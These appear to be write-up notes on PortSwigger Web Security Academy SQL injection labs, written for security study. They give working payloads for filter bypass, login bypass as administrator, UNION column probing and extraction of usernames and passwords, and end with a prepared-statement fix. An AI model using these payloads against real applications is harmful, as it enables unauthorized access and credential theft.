# PortSwigger Web Security Academy: SQL Injection

Labs done with Burp Suite Community (Proxy + Repeater).

---

## Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data
**Goal:** Show unreleased products.

The category filter builds:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
**Payload** (in the `category` parameter):
```
'+OR+1=1--
```
Resulting query:
```sql
SELECT * FROM products WHERE category = '' OR 1=1--' AND released = 1
```
`OR 1=1` makes every row match; `--` comments out the `released` check.

## Lab: SQL injection vulnerability allowing login bypass
**Goal:** Log in as `administrator` without the password.

**Payload** (username field):
```
administrator'--
```
The password check is commented out:
```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = '...'
```

## Lab: SQL injection UNION attack, determining the number of columns
**Goal:** Find how many columns the query returns.

```
'+UNION+SELECT+NULL--
'+UNION+SELECT+NULL,NULL--
'+UNION+SELECT+NULL,NULL,NULL--
```
Keep adding `NULL` until the error disappears. (`ORDER BY 1--`, `ORDER BY 2--`, ... works too.)

## Lab: SQL injection UNION attack, finding a column containing text
**Goal:** Find which column can display a string.

```
'+UNION+SELECT+'abc',NULL,NULL--
'+UNION+SELECT+NULL,'abc',NULL--
```
The column that doesn't error and shows `abc` on the page is usable for output.

## Lab: SQL injection UNION attack, retrieving data from other tables
**Goal:** Get the administrator's password from the `users` table.

```
'+UNION+SELECT+username,+password+FROM+users--
```
Then log in with the returned credentials.

---

## Takeaways
- Workflow: find the injection point → break the query (`'`) → find column count → find text column → pull data.
- **Fix:** parameterized queries / prepared statements, e.g. in PHP:
  ```php
  $stmt = $pdo->prepare("SELECT * FROM products WHERE category = ?");
  $stmt->execute([$category]);
  ```
